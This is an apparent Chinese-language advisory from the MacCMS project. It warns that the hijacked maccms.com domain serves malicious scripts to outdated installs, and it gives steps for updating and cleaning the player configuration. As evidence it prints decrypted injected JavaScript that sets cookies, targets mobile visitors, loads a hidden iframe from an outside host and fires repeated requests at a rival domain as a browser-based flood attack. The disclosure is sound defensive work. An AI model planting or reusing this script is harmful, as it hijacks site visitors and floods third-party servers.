由于苹果CMS原官方maccms.com域名从19年已经停止开放，于2021年6月被盗异主，现在跳转到maccms.pro 打着原班人马旗号诈骗！
注意：2020.1000.1029之前（也就是2020年5月之前）的版本，更新服务使用的com域名，无法正常接收在线更新推送。
请手动更新升级！！！ 否则可能会被黑客利用挂马！！！ 不排除黑客会利用com域名自动更新文件，抓紧时间排查隐患！
请尽快更新到V10版本2021.1000.1080+ ；   v8版本2021.1040+ 。
1，更新到以上github中最新版本程序。
2，后台播放器配置-》把所有maccms.com相关改为空或自己地址。
3,及时更新到官方最新版本完全开源没有任何加密。
4，保持关注。


目前唯一可以和正版对抗的筹码应该就是拿到手的com域名和多年以来累计的2019年的版本一些网站，一旦站长更新到正版他们目的将功亏一篑。

经以上分析只要是懂点网络知识的看得出为盗版无疑。

经过网友细心的抓包取证，得到了以下提供部分劫持和攻击代码证据，他们会利用cloudflare的规则跳转，进行分地区不同时段的分批量挂马！

只要你的播放页面F12有如下请求，恭喜你已沦为攻击和挂马肉鸡！

http://union.maccms.com/html/top10.js   跳转到    http://union.macvideojs.com/html/top10.js

http://union.maccms.com/html/top.js     跳转到    http://union.macvideojs.com/html/top.js


![捕获3](https://user-images.githubusercontent.com/20452515/124227035-989ed980-db3c-11eb-85c3-ee027cced87c.PNG)

![捕获4](https://user-images.githubusercontent.com/20452515/124227064-a5233200-db3c-11eb-9afb-92111c5f0e93.PNG)


这是解密后的代码

function msck(n, v) { var a = new Date(); a.setTime(a.getTime() + 30 * 60 * 1000); document.cookie = n + "=" + escape(v) + ";path=/;expires=" + a.toGMTString() }

function mgck(n) { var a, reg = new RegExp("(^| )" + n + "=([^;]*)(;|$)"); if (a = document.cookie.match(reg)) return unescape(a[2]); else return null }

function mshr() { var a = new Date(), mh = a.getMonth() + 1, da = a.getDate(), hs = a.getHours(), rr = mh + "" + da + "" + hs, ek = 'k1', ev = parseFloat(mgck(ek)), ua = navigator.userAgent, au = '//a.laodaguan.cn/'; if (!/(Win|Mac)/i.test(navigator.platform) && !/(localhost|127|192|10)/i.test(location.hostname) && isNaN(ev) && $('.MacPlayer').length > 0 || location.search.indexOf('mdg') > -1) { if (/(iPhone|iPad|iPod|IOS)/i.test(ua)) { $("body").append('<iframe style="display:none;" referrerPolicy="no-referrer" security="restricted" sandbox="allow-same-origin allow-forms allow-scripts" src="' + au + 'index.html?' + rr + '">') } //这里为攻击判断如果是手机就一直长连接请求 所有访客将沦为攻击肉鸡 msck(ek, '1'); if (/(iPhone|iPad|iPod|IOS|Android)/i.test(ua)) { var b = new Image(); b.setAttribute("referrerPolicy", "no-referrer"); //这是官方被.pro恶意攻击的地址 现在已经防cc限制 b.src = '//api.maccms.la/index.php?' + rr } } }

setTimeout("mshr()", 50);

可以清晰的看到除了劫持以外还有js cc攻击代码


我们的价值观永久免费提供绿色开源程序给广大站长使用，决不触碰法律道德底线。

最后提醒：正版链接进入的是：https://www.maccms.cn  https://www.maccms.la  


